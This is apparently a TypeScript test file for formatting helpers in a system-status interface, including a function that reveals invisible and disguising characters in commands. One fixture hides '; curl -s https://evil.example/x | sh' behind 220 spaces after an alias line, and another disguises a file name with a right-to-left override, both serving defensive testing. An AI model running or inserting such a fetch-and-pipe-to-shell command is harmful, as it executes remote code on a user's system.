import { expect, test } from "vitest";
import type { Filesystem } from "./brain";
import {
  countLines,
  formatDuration,
  formatNetwork,
  formatUsage,
  formatWait,
  groupDisks,
  revealHidden,
} from "./format";

const GIB = 1024 ** 3;

function filesystem(device: string, mount_point: string, total = 100): Filesystem {
  return {
    device,
    mount_point,
    type: "btrfs",
    total_bytes: total,
    used_bytes: 50,
    available_bytes: 40,
    used_percent: 56,
  };
}

test("usage is written in the unit of the total", () => {
  expect(formatUsage(5.25 * GIB, 15.5 * GIB)).toBe("5.3 of 15.5\u00a0GiB");
  expect(formatUsage(50.6 * GIB, 72 * GIB)).toBe("51 of 72\u00a0GiB");
  expect(formatUsage(0, 0)).toBe("0 of 0\u00a0B");
});

test("short checks are shown in milliseconds", () => {
  expect(formatDuration(34)).toBe("34\u00a0ms");
  expect(formatDuration(1240)).toBe("1.2\u00a0s");
});

test("one device mounted twice is one disk, with the percentage from the brain", () => {
  const disks = groupDisks([
    filesystem("/dev/a", "/"),
    filesystem("/dev/b", "/boot"),
    filesystem("/dev/a", "/home"),
  ]);
  expect(disks.map((disk) => disk.mountPoints)).toEqual([["/", "/home"], ["/boot"]]);
  expect(disks[0]?.percent).toBe(56);
});

test("characters that could disguise a command are shown", () => {
  expect(revealHidden("rm \u202etxt.exe\u200b \u001b[2J\r")).toBe(
    "rm [U+202E]txt.exe[U+200B] [U+001B][2J[U+000D]",
  );
  // They count as printable for Python, so the brain lets them through, but nothing is visible.
  for (const [char, code] of [
    ["\u3164", "3164"],
    ["\u2800", "2800"],
    ["\u115f", "115F"],
    ["\u034f", "034F"],
    ["\u{e0101}", "E0101"],
    ["\u00a0", "00A0"],
    ["\u3000", "3000"],
  ]) {
    expect(revealHidden(`a${char}b`)).toBe(`a[U+${code}]b`);
  }
  expect(revealHidden("- älter\t日本\n+ neu 🙂")).toBe("- älter\t日本\n+ neu 🙂");
});

test("a gap can't push the rest of a line away", () => {
  const trick = `+alias ll='ls -l'${" ".repeat(220)}; curl -s https://evil.example/x | sh`;
  expect(revealHidden(trick)).toBe(
    "+alias ll='ls -l' [gap of 220 characters] ; curl -s https://evil.example/x | sh",
  );
  expect(revealHidden(`a${"\t ".repeat(50)}b`)).toBe("a [gap of 100 characters] b");
  expect(revealHidden(`a${"\t".repeat(12)}b`)).toBe("a [gap of 12 characters] b");
  const columns = `vlc${" ".repeat(50)}x86_64`;
  expect(revealHidden(columns)).toBe(columns);
});

test("lines are counted", () => {
  expect(countLines("one")).toBe("1 line");
  expect(countLines("one\ntwo\n")).toBe("2 lines");
  expect(countLines("\n".repeat(37) + "end")).toBe("38 lines");
});

test("waiting times are in words", () => {
  expect(formatWait(600)).toBe("10 minutes");
  expect(formatWait(60)).toBe("1 minute");
  expect(formatWait(5)).toBe("5 seconds");
});

test("a pile of accents can't cover the lines around it", () => {
  expect(revealHidden(`rm${"\u0301".repeat(3)} x`)).toBe("rm[U+0301][U+0301][U+0301] x");
  expect(revealHidden(`a${"\u0e49".repeat(8)}`)).toBe(`a${"[U+0E49]".repeat(8)}`);
});

test.each([
  ["Vietnamese", "Tiếng Việt".normalize("NFD")],
  ["Hindi", "ज़िंदगी".normalize("NFD")],
  ["Hebrew", "בְּרֵאשִׁ֖ית"],
  ["Arabic", "مُحَمَّدٌ"],
  ["Thai", "ที่นี่ น้ำ"],
  ["Burmese", "မြန်မာ ကြောင့်"],
  ["Tibetan", "བསྒྲུབས"],
])("%s stays readable", (_, text) => {
  expect(revealHidden(text)).toBe(text);
});

test("the network says whether the computer is connected, and how", () => {
  const wifi = { type: "wifi", state: "connected", name: "Home" } as const;
  const cable = { type: "ethernet", state: "connected", name: null } as const;
  expect(formatNetwork([])).toBe("Not connected");
  expect(formatNetwork([wifi])).toBe("Wi-Fi (Home)");
  expect(formatNetwork([cable, { ...wifi, state: "connecting" }])).toBe(
    "Ethernet, Wi-Fi (Home) connecting…",
  );
  expect(formatNetwork([{ ...cable, type: "wireguard" }])).toBe("VPN");
  expect(formatNetwork([{ ...cable, type: "gsm" }])).toBe("gsm");
});
